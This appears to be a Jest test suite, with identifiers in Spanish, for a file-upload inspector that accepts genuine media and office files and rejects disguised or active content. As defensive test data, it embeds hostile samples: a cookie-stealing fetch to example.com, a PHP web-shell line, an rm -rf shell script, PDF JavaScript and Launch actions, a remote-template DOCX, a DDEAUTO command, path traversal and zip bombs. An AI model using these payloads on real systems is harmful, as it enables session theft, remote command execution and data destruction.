import {
  docx,
  Entrada,
  generarMedios,
  heic,
  Medio,
  ole,
  pdf,
  relacion,
  xlsx,
  zip,
} from '../../test/uploads-muestras';
import { inspeccionarArchivo } from './inspeccionar-archivo';
import { ArchivoNoPermitido } from './tipos-permitidos';

let medios: Record<Medio, Buffer>;
beforeAll(() => {
  medios = generarMedios();
}, 180_000);

const rechaza = (datos: Buffer) =>
  expect(inspeccionarArchivo(datos)).rejects.toBeInstanceOf(ArchivoNoPermitido);

const pegar = (...partes: (Buffer | string)[]) =>
  Buffer.concat(partes.map((p) => Buffer.from(p)));

describe('formatos legítimos', () => {
  it.each<[Medio, string, string]>([
    ['jpg', 'jpg', 'imagen'],
    ['png', 'png', 'imagen'],
    ['webp', 'webp', 'imagen'],
    ['gif', 'gif', 'imagen'],
    ['avif', 'avif', 'imagen'],
    ['mp4', 'mp4', 'video'],
    ['mov', 'mov', 'video'],
    ['3gp', '3gp', 'video'],
    ['webm', 'webm', 'video'],
    ['vp9.webm', 'webm', 'video'],
    ['voz.webm', 'webm', 'audio'],
    ['m4a', 'm4a', 'audio'],
    ['opus.ogg', 'ogg', 'audio'],
    ['vorbis.ogg', 'ogg', 'audio'],
    ['mp3', 'mp3', 'audio'],
    ['wav', 'wav', 'audio'],
    ['aac', 'aac', 'audio'],
    ['amr', 'amr', 'audio'],
  ])('%s', async (muestra, extension, categoria) => {
    await expect(inspeccionarArchivo(medios[muestra])).resolves.toEqual({
      extension,
      categoria,
    });
  });

  it.each<[string, () => Buffer, string]>([
    ['HEIC', heic, 'heic'],
    ['PDF', () => pdf(), 'pdf'],
    ['PDF con flujo de objetos', () => pdf('', '<< /Title (Acta) >>'), 'pdf'],
    ['DOCX', () => docx(), 'docx'],
    [
      'DOCX con enlace y plantilla del computador del autor',
      () =>
        docx([
          {
            nombre: 'word/_rels/document.xml.rels',
            contenido: relacion('hyperlink', 'https://example.com'),
          },
          {
            nombre: 'word/_rels/settings.xml.rels',
            contenido: relacion('attachedTemplate', 'file:///C:\\p\\a.dotx'),
          },
        ]),
      'docx',
    ],
    [
      'XLSX con un gráfico (lleva otro libro dentro)',
      () => xlsx([{ nombre: 'xl/embeddings/datos.xlsx', contenido: 'x' }]),
      'xlsx',
    ],
    ['DOC antiguo', () => ole(['WordDocument', '1Table']), 'doc'],
    ['XLS antiguo', () => ole(['Workbook']), 'xls'],
    [
      'DOC con una hoja de cálculo incrustada sigue siendo DOC',
      () => ole(['WordDocument', 'ObjectPool'], ['Workbook']),
      'doc',
    ],
  ])('%s', async (_, crear, extension) => {
    await expect(inspeccionarArchivo(crear())).resolves.toMatchObject({
      extension,
    });
  });
});

describe('código y ejecutables disfrazados', () => {
  it.each<[string, string]>([
    ['HTML', '<!doctype html><script>alert(1)</script>'],
    [
      'SVG con script',
      '<svg xmlns="http://www.w3.org/2000/svg"><script/></svg>',
    ],
    ['JavaScript', 'fetch("https://example.com/" + document.cookie)'],
    ['PHP', '<?php system($_GET["c"]); ?>'],
    ['script de consola', '#!/bin/sh\nrm -rf /tmp/x\n'],
    ['ejecutable de Windows', 'MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00'],
    ['ejecutable de Linux', '\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00'],
    ['texto', 'hola, esto es solo texto'],
    ['vacío', ''],
  ])('%s', async (_, contenido) => {
    await rechaza(Buffer.from(contenido, 'latin1'));
  });

  const html = '<html><body><script>alert(1)</script></body></html>';
  it.each<[string, string]>([
    ['JPEG', '\xff\xd8\xff\xe0'],
    ['PNG', '\x89PNG\r\n\x1a\n'],
    ['GIF', 'GIF89a'],
    ['WEBP', 'RIFF\x40\x00\x00\x00WEBP'],
    ['WAV', 'RIFF\x40\x00\x00\x00WAVE'],
    ['MP4', '\x00\x00\x00\x10ftypisom\x00\x00\x00\x00'],
    ['WebM', '\x1a\x45\xdf\xa3'],
    ['OGG', 'OggS\x00\x02'],
    ['MP3', 'ID3\x04\x00\x00\x00\x00\x00\x00'],
    ['PDF', '%PDF-1.7\n'],
    ['Word antiguo', '\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1'],
    ['ZIP', 'PK\x03\x04'],
  ])('solo la firma de %s seguida de una página', async (_, firma) => {
    await rechaza(pegar(Buffer.from(firma, 'latin1'), html));
  });

  it.each<Medio>(['jpg', 'png', 'gif', 'mp3'])(
    'un %s válido con una página pegada al final',
    async (muestra) => {
      await rechaza(pegar(medios[muestra], '<script>alert(1)</script>'));
    },
  );

  it.each<Medio>(['png', 'webp', 'mp4', 'webm', 'wav'])(
    'un %s cortado a la mitad temprana',
    async (muestra) => {
      await rechaza(medios[muestra].subarray(0, 40));
    },
  );

  it.each<Medio>(['mkv', 'bmp'])('formato no autorizado: %s', async (m) => {
    await rechaza(medios[m]);
  });
});

describe('PDF con contenido activo', () => {
  it.each<[string, () => Buffer]>([
    ['JavaScript', () => pdf('3 0 obj\n<< /S /JavaScript /JS (x) >>\nendobj')],
    ['nombre camuflado', () => pdf('3 0 obj\n<< /S /J#61vaScript >>\nendobj')],
    ['lanzar un programa', () => pdf('3 0 obj\n<< /S /Launch >>\nendobj')],
    ['archivo adjunto', () => pdf('3 0 obj\n<< /EmbeddedFiles 5 0 R >>')],
    ['oculto en un flujo comprimido', () => pdf('', '<< /S /JavaScript >>')],
    ['flujo que se infla sin control', () => pdf('', 'a'.repeat(9_000_000))],
    ['sin final', () => pdf().subarray(0, 60)],
  ])('%s', async (_, crear) => {
    await rechaza(crear());
  });
});

describe('documentos de Office manipulados', () => {
  const con = (...extra: Entrada[]) => docx(extra);

  it.each<[string, () => Buffer]>([
    ['macros', () => con({ nombre: 'word/vbaProject.bin', contenido: 'x' })],
    [
      'tipo con macros declarado',
      () =>
        zip([
          {
            nombre: '[Content_Types].xml',
            contenido:
              '<Types><Override ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>',
          },
          { nombre: 'word/document.xml', contenido: '<w/>' },
        ]),
    ],
    [
      'objeto incrustado',
      () => con({ nombre: 'word/embeddings/oleObject1.bin', contenido: 'x' }),
    ],
    [
      'ejecutable dentro',
      () => con({ nombre: 'word/media/foto.exe', contenido: 'MZ' }),
    ],
    [
      'plantilla remota',
      () =>
        con({
          nombre: 'word/_rels/settings.xml.rels',
          contenido: relacion('attachedTemplate', 'https://malo.example/x'),
        }),
    ],
    [
      'plantilla remota camuflada',
      () =>
        con({
          nombre: 'word/_rels/settings.xml.rels',
          contenido: relacion('attachedTemplate', '&#104;ttp://malo.example'),
        }),
    ],
    ['orden DDE', () => docx([], '<w:instrText>DDEAUTO cmd</w:instrText>')],
    ['ruta que escapa', () => con({ nombre: '../fuera.xml', contenido: 'x' })],
    [
      'nombres repetidos',
      () => con({ nombre: 'word/document.xml', contenido: 'otro' }),
    ],
    [
      'índice y cabecera con nombres distintos',
      () => con({ nombre: 'a.xml', nombreLocal: 'b.xml', contenido: 'x' }),
    ],
    [
      'entrada cifrada',
      () => con({ nombre: 'a.xml', contenido: 'x', opciones: 1 }),
    ],
    [
      'bomba de descompresión',
      () => con({ nombre: 'word/grande.xml', contenido: Buffer.alloc(8e6) }),
    ],
    [
      'tamaño declarado falso',
      () =>
        con({
          nombre: 'word/grande.xml',
          contenido: Buffer.alloc(8e6),
          tamanoDeclarado: 100,
        }),
    ],
    ['datos pegados al final', () => pegar(docx(), 'sobra')],
    ['ZIP común', () => zip([{ nombre: 'nota.txt', contenido: 'hola' }])],
    [
      'APK',
      () =>
        zip([
          { nombre: 'AndroidManifest.xml', contenido: 'x' },
          { nombre: 'classes.dex', contenido: 'dex' },
        ]),
    ],
    ['instalador MSI (OLE2)', () => ole(['SummaryInformation'])],
    ['DOC con macros', () => ole(['WordDocument', 'Macros'])],
    ['XLS con macros', () => ole(['Workbook', '_VBA_PROJECT_CUR'])],
    [
      'DOC con programa empaquetado',
      () => ole(['WordDocument'], ['\x01Ole10Native']),
    ],
    ['documento con contraseña', () => ole(['EncryptedPackage'])],
  ])('%s', async (_, crear) => {
    await rechaza(crear());
  });
});

describe('robustez', () => {
  it('archivos dañados al azar nunca cuelgan ni dan un error distinto', async () => {
    let semilla = 7;
    const azar = (n: number) => {
      semilla = (semilla * 48271) % 2147483647;
      return semilla % n;
    };
    const base = [...Object.values(medios), docx(), ole(['Workbook']), pdf()];
    for (const original of base) {
      for (let intento = 0; intento < 150; intento++) {
        const copia = Buffer.from(
          original.subarray(0, 1 + azar(original.length)),
        );
        for (let k = 0; k < 4; k++) {
          copia[azar(Math.min(copia.length, 600))] = azar(256);
        }
        await inspeccionarArchivo(copia).catch((error) =>
          expect(error).toBeInstanceOf(ArchivoNoPermitido),
        );
      }
    }
  }, 120_000);
});
